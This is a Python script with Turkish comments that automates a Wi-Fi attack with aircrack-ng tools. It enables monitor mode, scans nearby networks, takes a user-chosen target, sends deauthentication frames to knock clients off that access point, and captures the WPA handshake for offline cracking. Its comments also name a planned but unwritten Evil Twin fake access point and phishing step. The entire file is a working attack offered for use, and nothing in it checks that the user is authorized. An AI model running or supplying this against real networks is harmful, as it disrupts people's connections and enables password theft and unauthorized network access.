# dosya adi: wifi_denetim.py

import os
import subprocess
import time

# --- Yapilandirma (Adaptorunuz takildiginda ismini buraya yazin) ---
# Adaptorunuz takildiginda: 'iwconfig' komutu ile adaptorun ismini (ornegin wlan1) ogrenin
ADAPTOR_ADI = "wlan1" # Harici adaptörünüzün adı (adaptörü takınca kontrol edilmeli!)
HANDSHAKE_DOSYA = "handshake_yakalama"

def komut_calistir(komut, hata_mesaji="Komut basarisiz oldu."):
    """Komutu calistirir ve basarili olup olmadigini kontrol eder."""
    print(f"\n[+] Calistiriliyor: {komut}")
    try:
        # shell=True kullanmak komutlari kolaylastirir, ancak dikkatli kullanilmalidir.
        sonuc = subprocess.run(komut, shell=True, check=True, capture_output=True, text=True)
        return sonuc.stdout
    except subprocess.CalledProcessError as e:
        print(f"[-] HATA: {hata_mesaji}")
        print(f"[-] Hata detaylari: {e.stderr}")
        return None
    except FileNotFoundError:
        print("[-] HATA: Komut bulunamadi. Gerekli araclari (aircrack-ng vb.) kurdunuz mu?")
        return None

def main():
    # 1. Monitor Modu'nu Baslatma
    print("--- ADIM 1: Wi-Fi Adaptoru Monitor Modu'na aliniyor ---")
    
    # 'airmon-ng' kullanmak en guvenilir yoldur. Adaptor ismini 'wlan1mon' yapar.
    komut_calistir(f"sudo airmon-ng check kill", "Bazi isler (network-manager vb.) durdurulamadi.")
    komut_calistir(f"sudo airmon-ng start {ADAPTOR_ADI}", "Monitor modu baslatilamadi. Adaptorunuz uyumlu mu?")
    
    # Adaptorun monitor modu adi (wlan1mon)
    monitor_adaptor = f"{ADAPTOR_ADI}mon"
    print(f"[+] Monitor modu adaptor adi: {monitor_adaptor}")
    
    # 2. Cevredeki Aglari Tarama (airodump-ng)
    print("\n--- ADIM 2: Cevredeki Wi-Fi aglari taranıyor (30 saniye) ---")
    
    # airodump-ng'yi calistirip tarama sonuclarini bir dosyaya yazar
    komut_calistir(f"sudo timeout 30 airodump-ng {monitor_adaptor} -w {HANDSHAKE_DOSYA} --output-format csv", "Tarama basarisiz.")
    
    # Taranan aglari okuma
    # (Bu kisimda taranan aglarin okunup kullaniciya gosterilmesi gerekir)
    # Basitlik icin, kullanicidan manuel BSSID isteyelim.
    
    if not os.path.exists(f"{HANDSHAKE_DOSYA}-01.csv"):
        print("[-] HATA: Tarama dosyasini bulamadim. Islem durduruluyor.")
        komut_calistir(f"sudo airmon-ng stop {monitor_adaptor}")
        return

    print("\n[!] Tarama tamamlandi. Listeden BSSID secimi yapilmalidir.")
    # Dosyayi okuyup tablo halinde gostermek icin gelistirme yapilabilir.
    
    # 3. Target Belirleme
    target_bssid = input("Target BSSID (MAC Adresi) girin (Ornek: 00:11:22:33:44:55): ")
    target_kanal = input("Target kanal numarasini girin (Ornek: 6): ")
    target_essid = input("Target ESSID (Ag adi) girin: ") # Evil Twin icin gerekli
    
    # 4. Handshake Yakalama ve Deauth (Ayni anda)
    print(f"\n--- ADIM 3: '{target_essid}' agina yonelik Handshake yakalama ve Deauth baslatiliyor ---")
    
    # Handshake yakalama (Arka planda calismali)
    # Bu komut ile airodump-ng, sadece hedef agi dinler ve Handshake yakalamaya calisir.
    print(f"[+] Handshake yakalama arka planda baslatildi. Dosya: {HANDSHAKE_DOSYA}-01.cap")
    komut_calistir(f"sudo airodump-ng {monitor_adaptor} --bssid {target_bssid} -c {target_kanal} -w {HANDSHAKE_DOSYA} &")
    
    time.sleep(5) # Airodump-ng'nin baslamasini bekle
    
    # Deauth Saldırısı (5 defa baglantiyi kes)
    print("[+] Deauthentication saldirisi baslatildi...")
    komut_calistir(f"sudo aireplay-ng --deauth 5 -a {target_bssid} {monitor_adaptor}", "Deauth basarisiz.")
    
    print("\n[+] 10 saniye Handshake yakalamayi bekliyoruz...")
    time.sleep(10)
    
    # 5. islemleri durdurma
    komut_calistir("sudo killall airodump-ng", "Airodump-ng durdurulamadi.")
    
    # 6. Evil Twin (Sahte AP) ve Phishing adimlari
    # Bu adimlar (hostapd ve dnsmasq ile sahte AP kurmak) cok fazla konfigurasyon gerektirdigi icin
    # bu script taslagina eklenmemistir. Bu, ayri bir adimda Python ile otomatize edilebilir.
    
    print("\n--- ADIM 4: Sonuclar ---")
    print(f"[+] Handshake yakalama denemesi tamamlandi. Kontrol edin: {HANDSHAKE_DOSYA}-01.cap")
    
    # Monitor modunu kapat
    komut_calistir(f"sudo airmon-ng stop {monitor_adaptor}")

if __name__ == "__main__":
    main()